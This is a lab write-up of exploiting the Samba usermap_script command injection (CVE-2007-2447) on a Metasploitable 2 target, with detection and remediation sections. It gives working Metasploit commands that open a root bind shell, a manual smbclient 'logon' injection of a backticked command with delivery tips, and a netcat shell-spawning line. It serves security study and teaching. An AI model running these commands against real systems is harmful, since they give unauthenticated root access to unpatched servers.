# Write-up 02 — Samba usermap_script Command Injection (CVE-2007-2447)

| | |
|---|---|
| **Target** | VULN01 (Metasploitable 2), `10.10.30.10`, LAN_VULN |
| **Attacker** | KALI01, `10.10.20.10`, LAN_ATTACK |
| **Service** | SMB / Samba 3.0.20-Debian on TCP/139 and TCP/445 |
| **Vulnerability** | Shell command injection via the `username map script` option (CVE-2007-2447) |
| **Impact** | Unauthenticated remote root command execution |
| **Result** | `uid=0(root)` on VULN01 via two independent methods |

> Lab note: everything runs on isolated VirtualBox internal networks on a single host.
> LAN_VULN has no internet access and no route out except through FW01.

## 1. Target

Full compromise of the Samba file-sharing service on VULN01, again comparing an
automated (Metasploit) and a manual technique, and reusing the firewall lesson from the
vsftpd write-up.

## 2. Reconnaissance

From the earlier nmap scan (see `recon-services.txt`):

```
139/tcp  open  netbios-ssn  Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn  Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)

Host script results:
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery:
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: metasploitable
|   NetBIOS computer name:
|   Domain name: localdomain
|   FQDN: metasploitable.localdomain
|_  System time: 2026-12-12T03:22:52-05:00
```

Findings:

- **Samba 3.0.20** — the version range affected by CVE-2007-2447.
- SMB message signing disabled (a separate weakness, not used here).

## 3. The vulnerability

Samba can be configured with a `username map script` — an external script that Samba runs
to translate an incoming username into a local one. In Samba 3.0.x this username is passed
to a shell **without sanitising shell metacharacters**. An attacker who puts a shell
command in backticks inside the username gets that command executed by the Samba process,
which runs as **root**.

Unlike the vsftpd backdoor (malicious planted code), this is a genuine **input-validation
bug** in Samba: untrusted input (the SMB username) reaches a shell unescaped. No valid
credentials are required — the command runs during the login attempt itself.

## 4. Exploitation

### Method A — Metasploit (bind shell)

The same firewall constraint as vsftpd applies: the module's default payload is a
**reverse** shell, which VULN01 cannot deliver (LAN_VULN blocks outbound). A **bind**
payload is required.

```
msf > use exploit/multi/samba/usermap_script
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf exploit(multi/samba/usermap_script) > set RHOSTS 10.10.30.10
msf exploit(multi/samba/usermap_script) > set PAYLOAD cmd/unix/bind_netcat
msf exploit(multi/samba/usermap_script) > run
[*] Started bind TCP handler against 10.10.30.10:4444
[*] Command shell session 2 opened (10.10.20.10:39539 -> 10.10.30.10:4444)

id
uid=0(root) gid=0(root)
hostname
metasploitable
```

![Metasploit usermap_script with the bind_netcat payload opens an interactive root shell on VULN01; id returns uid=0(root)](../screenshots/phase4-samba-msf-bind.webp)

Note the banner line `No payload configured, defaulting to cmd/unix/reverse_netcat` — the
default is a reverse shell, which is exactly what the lab firewall blocks.

### Method B — Manual (smbclient, command injection)

The idea: log in with a **username that is actually a shell command** in backticks, and
have it write proof of root to a file, then retrieve that file over the anonymous `tmp`
share.

Two details made this work where a first attempt failed:

- **Use the interactive `logon` command, not `-U` on the command line.** Passing the
  crafted username with `-U` negotiated in a way that never reached the vulnerable code
  path (the injected command did not run). The `logon` command sends the raw username in a
  fresh SMB session setup, which does trigger the `username map script`.
- **Force SMB1** with `--option='client min protocol=NT1'`, because Metasploitable only
  speaks SMB1 and a modern smbclient disables it by default.

**Step 1 — connect anonymously, then inject via `logon`:**

```
$ smbclient //10.10.30.10/tmp -N --option='client min protocol=NT1'
Anonymous login successful
smb: \> logon "/=`id>/tmp/pwn`"
Password:
session setup failed: NT_STATUS_LOGON_FAILURE
smb: \> quit
```

`NT_STATUS_LOGON_FAILURE` is expected — the "username" is not a real user, so the login
fails, but the backtick command has already run as root.

**Step 2 — retrieve the proof file over the anonymous share and read it:**

```
$ smbclient //10.10.30.10/tmp -N -c 'get pwn' --option='client min protocol=NT1' && cat pwn
Anonymous login successful
getting file \pwn of size 24 as pwn (2.3 KiloBytes/sec)
uid=0(root) gid=0(root)
```

The file `/tmp/pwn` was created by the Samba process (root) from the injected `id`
command, proving root-level remote command execution by hand.

![Manual exploitation: the smbclient logon command injects id>/tmp/pwn as a crafted username, then the file is fetched over the anonymous tmp share and prints uid=0(root)](../screenshots/phase4-samba-manual-logon.webp)

## 5. Observations worth keeping

- **Firewall again decides bind vs reverse.** As with vsftpd, only a bind shell worked
  from Metasploit — the egress block on LAN_VULN defeats the default reverse payload.
- **A bind shell from this bug is racy by hand.** A manual `nc -l -e /bin/sh` injected
  through the username only lives for a moment before the Samba child process exits, so a
  human connecting with `nc` a few seconds later gets *Connection refused*. Metasploit wins
  the race because it connects back in milliseconds. For a reliable manual proof, writing a
  file (above) is better than chasing an interactive bind shell.
- **Delivery matters.** The identical payload idea failed via `smbclient -U` and succeeded
  via the interactive `logon` command — a reminder that how a request is sent can decide
  whether a vulnerable code path is reached.

## 6. Detection (blue team)

- Samba/auth logs showing usernames that contain shell metacharacters (backticks, `;`,
  `/=`) or failed logons for impossible usernames.
- Unexpected child processes of `smbd` (a shell, `nc`, etc.).
- On a sensitive segment, firewall logs of blocked outbound attempts from the file server
  (the reverse-shell callback that FW01 drops).

## 7. Root cause and remediation

- **Root cause:** untrusted SMB usernames passed to a shell unescaped when
  `username map script` is set (CVE-2007-2447), fixed in Samba 3.0.25.
- **Remediation:**
  - Upgrade Samba to a patched version (3.0.25 or later).
  - Avoid `username map script`; if username mapping is needed, use a static
    `username map` file instead of a script.
  - Restrict SMB exposure with host/network firewall rules and disable SMB1.
  - Keep egress filtering on sensitive segments (already in place here).

## 8. Summary

Unauthenticated remote root command execution was achieved on VULN01 through the Samba
`username map script` injection, both with Metasploit (an interactive bind shell) and by
hand (command injection via `smbclient logon`, proven with a root-owned file). The exercise
reinforced the firewall's role in blocking reverse shells and showed how payload delivery
and timing affect what succeeds.
